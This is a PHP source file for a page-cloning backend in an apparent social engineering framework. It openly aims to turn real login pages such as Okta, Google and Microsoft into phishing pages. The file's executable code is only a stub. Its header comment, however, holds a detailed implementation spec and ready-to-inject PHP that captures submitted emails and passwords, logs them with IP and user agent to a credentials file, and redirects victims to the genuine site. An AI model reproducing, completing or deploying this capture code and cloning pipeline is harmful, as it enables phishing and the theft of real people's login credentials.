<?php
/**
 * cloner.php — Page Cloner Backend
 * Pretext Social Engineering Framework
 *
 * Accepts a POST request with a target URL and cloning options,
 * fetches the page, strips tracking/analytics, inlines assets,
 * and returns cleaned HTML ready for use as a phishing login page.
 *
 * ── Expected request (JSON POST) ────────────────────────────────────────────
 *
 * {
 *   "url":           "https://login.example.com",
 *   "fetchMethod":   "simple" | "rendered",
 *   "cleanupLevel":  "standard" | "aggressive" | "maximum",
 *   "imageHandling": "base64" | "download" | "external",
 *   "fontHandling":  "cdn" | "inline" | "strip",
 *   "outputFormat":  "php" | "html"
 * }
 *
 * ── Expected response (JSON) ─────────────────────────────────────────────────
 *
 * {
 *   "success": true,
 *   "html": "<!DOCTYPE html>...",
 *   "resources": {
 *     "imagesInlined":          5,
 *     "scriptsRemoved":        12,
 *     "trackersStripped":       3,
 *     "externalUrlsRemaining":  1,
 *     "externalUrls": ["https://fonts.googleapis.com/..."]
 *   },
 *   "warnings": []
 * }
 *
 * On failure:
 * {
 *   "success": false,
 *   "error": "Could not fetch URL: ..."
 * }
 *
 * ── Implementation notes ─────────────────────────────────────────────────────
 *
 * fetchMethod = "simple"
 *   Use cURL to fetch the raw HTML. Works for server-rendered pages.
 *   Steps:
 *     1. curl_init($url) with a realistic User-Agent
 *     2. Follow redirects (CURLOPT_FOLLOWLOCATION)
 *     3. Return response body as string
 *
 * fetchMethod = "rendered"
 *   Use a headless browser (Puppeteer via Node, or Playwright) for
 *   JavaScript-rendered pages (Okta, Google, some Microsoft flows).
 *   Steps:
 *     1. shell_exec("node headless-fetch.js " . escapeshellarg($url))
 *     2. Parse JSON output from the Node script
 *   Requires Node.js + Puppeteer installed on the server.
 *
 * cleanupLevel = "standard"
 *   Remove known tracker domains and script tags:
 *     - Google Analytics / Google Tag Manager (gtag, analytics.js, gtm.js)
 *     - Facebook Pixel (fbq, connect.facebook.net)
 *     - Hotjar (hj, hjid, hjsv, hotjar.com)
 *     - Intercom (intercomSettings, intercom.io)
 *     - Segment (analytics.js, cdn.segment.com)
 *     - Microsoft Clarity (clarity.ms)
 *   Use DOMDocument to parse HTML and iterate <script> tags.
 *   Match src attributes and inline content against a tracker list.
 *
 * cleanupLevel = "aggressive"
 *   Apply standard cleanup, then additionally:
 *     - Remove all <script> tags except the login form handler
 *     - Remove HTML comments
 *     - Remove unused <meta> tags (viewport keep, others remove)
 *     - Remove <noscript> blocks
 *     - Minify inline CSS (optional)
 *
 * cleanupLevel = "maximum"
 *   Remove all <script> tags entirely.
 *   Remove all event handler attributes (onclick, onload, etc.)
 *   Keep only HTML and CSS. Form posts directly to capture endpoint.
 *
 * imageHandling = "base64"
 *   For each <img src="...">, <source srcset="...">, and CSS url():
 *     1. Resolve the URL to absolute (using the base URL)
 *     2. Fetch with cURL
 *     3. base64_encode() the binary content
 *     4. Get MIME type from Content-Type header or file extension
 *     5. Replace src with "data:{mime};base64,{encoded}"
 *   Track count of images inlined for the resource report.
 *
 * imageHandling = "download"
 *   Download images to /templates/assets/{id}/ directory.
 *   Rewrite src attributes to relative paths.
 *   Return asset filenames in the response for deployment bundling.
 *
 * imageHandling = "external"
 *   Leave image URLs as-is (absolute URLs to the original server).
 *   Flag all external image URLs in the resource report.
 *
 * fontHandling = "cdn"
 *   Leave <link rel="stylesheet" href="fonts.googleapis.com/..."> as-is.
 *   Flag these in externalUrls in the resource report.
 *
 * fontHandling = "inline"
 *   Fetch the font CSS from Google/Adobe, then for each @font-face src:
 *     1. Fetch the font file (.woff2, .woff, .ttf)
 *     2. base64_encode() it
 *     3. Replace url() with the data URI
 *   Inline the entire resulting CSS into a <style> block.
 *
 * fontHandling = "strip"
 *   Remove all <link> tags pointing to font CDNs.
 *   Remove @font-face rules from inline CSS.
 *   System fonts will be used as fallback.
 *
 * outputFormat = "php"
 *   Wrap the cleaned HTML in a PHP file that:
 *     1. Intercepts the form submission at the top of the file
 *     2. Logs credentials to the standard logs/credentials.txt format
 *     3. Redirects to the real platform URL after capture
 *   Inject the PHP capture block before <!DOCTYPE html>.
 *   Rewrite the form action to point to the same file (self-referencing).
 *
 * outputFormat = "html"
 *   Return pure HTML with a <script> block that POSTs form data to
 *   capture.php via fetch() on form submission.
 *
 * ── Known tracker domains (partial list for implementation) ──────────────────
 *
 * $trackerDomains = [
 *     'google-analytics.com', 'googletagmanager.com', 'googleadservices.com',
 *     'connect.facebook.net', 'facebook.com/tr', 'hotjar.com',
 *     'intercom.io', 'cdn.segment.com', 'analytics.js',
 *     'clarity.ms', 'doubleclick.net', 'adnxs.com',
 *     'adsystem.com', 'amazon-adsystem.com', 'bat.bing.com',
 *     'sc-static.net', 'snap.licdn.com', 'static.ads-twitter.com'
 * ];
 *
 * ── Capture code to inject (PHP output format) ───────────────────────────────
 *
 * <?php
 * if ($_SERVER['REQUEST_METHOD'] === 'POST') {
 *     $email    = $_POST['email']    ?? $_POST['username'] ?? '';
 *     $password = $_POST['password'] ?? $_POST['pass']     ?? '';
 *     $ip       = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'];
 *     $ua       = $_SERVER['HTTP_USER_AGENT'] ?? '';
 *     $ts       = date('Y-m-d H:i:s');
 *     $line     = "[{$ts}] EMAIL: {$email} | PASS: {$password} | IP: {$ip} | UA: {$ua} | REFERER: cloned\n";
 *     file_put_contents(__DIR__ . '/logs/credentials.txt', $line, FILE_APPEND | LOCK_EX);
 *     header('Location: https://REAL_PLATFORM_URL/');
 *     exit;
 * }
 * ?>
 *
 */

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type');

// Only accept POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['success' => false, 'error' => 'Method not allowed']);
    exit;
}

// Parse request body
$input = json_decode(file_get_contents('php://input'), true);

if (!$input || empty($input['url'])) {
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Missing required field: url']);
    exit;
}

$url           = $input['url'];
$fetchMethod   = $input['fetchMethod']   ?? 'simple';
$cleanupLevel  = $input['cleanupLevel']  ?? 'standard';
$imageHandling = $input['imageHandling'] ?? 'base64';
$fontHandling  = $input['fontHandling']  ?? 'cdn';
$outputFormat  = $input['outputFormat']  ?? 'php';

// SECURITY: escape every user-controlled value before embedding it in the HTML
// response below (prevents reflected XSS in the preview pane). When the real
// fetching logic is implemented, it MUST also enforce an SSRF allowlist on the
// target URL and never write attacker-controlled paths to disk.
$url           = htmlspecialchars((string)$url, ENT_QUOTES, 'UTF-8');
$fetchMethod   = htmlspecialchars((string)$fetchMethod, ENT_QUOTES, 'UTF-8');
$cleanupLevel  = htmlspecialchars((string)$cleanupLevel, ENT_QUOTES, 'UTF-8');
$imageHandling = htmlspecialchars((string)$imageHandling, ENT_QUOTES, 'UTF-8');
$fontHandling  = htmlspecialchars((string)$fontHandling, ENT_QUOTES, 'UTF-8');
$outputFormat  = htmlspecialchars((string)$outputFormat, ENT_QUOTES, 'UTF-8');

// ── Stub response ─────────────────────────────────────────────────────────────
// Replace this block with the actual implementation described above.

$stubHtml = <<<HTML
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Cloner — Backend Not Implemented</title>
    <style>
        body {
            font-family: 'Segoe UI', sans-serif;
            background: #f0f2f5;
            display: flex;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            margin: 0;
            color: #1b1b1b;
        }
        .card {
            background: #fff;
            border: 1px solid #dde1e7;
            border-radius: 4px;
            padding: 40px 48px;
            max-width: 480px;
            text-align: center;
        }
        h2 { font-size: 18px; margin-bottom: 8px; }
        p  { font-size: 13px; color: #666; line-height: 1.6; margin-bottom: 12px; }
        .url { font-family: monospace; font-size: 12px; color: #888; word-break: break-all; }
        .params { background: #f5f5f5; border-radius: 3px; padding: 12px 16px; text-align: left; margin-top: 16px; }
        .params div { font-size: 12px; font-family: monospace; color: #555; padding: 2px 0; }
    </style>
</head>
<body>
    <div class="card">
        <h2>Cloner Backend Not Implemented</h2>
        <p>The cloner.php backend stub received your request successfully. Implement the cloning logic in cloner.php to replace this placeholder.</p>
        <div class="url">{$url}</div>
        <div class="params">
            <div>fetchMethod:   {$fetchMethod}</div>
            <div>cleanupLevel:  {$cleanupLevel}</div>
            <div>imageHandling: {$imageHandling}</div>
            <div>fontHandling:  {$fontHandling}</div>
            <div>outputFormat:  {$outputFormat}</div>
        </div>
    </div>
</body>
</html>
HTML;

echo json_encode([
    'success' => true,
    'stub'    => true,
    'html'    => $stubHtml,
    'resources' => [
        'imagesInlined'         => 0,
        'scriptsRemoved'        => 0,
        'trackersStripped'      => 0,
        'externalUrlsRemaining' => 0,
        'externalUrls'          => []
    ],
    'warnings' => [
        'cloner.php is running in stub mode. Implement the cloning logic described in the file comments to activate this feature.'
    ]
]);
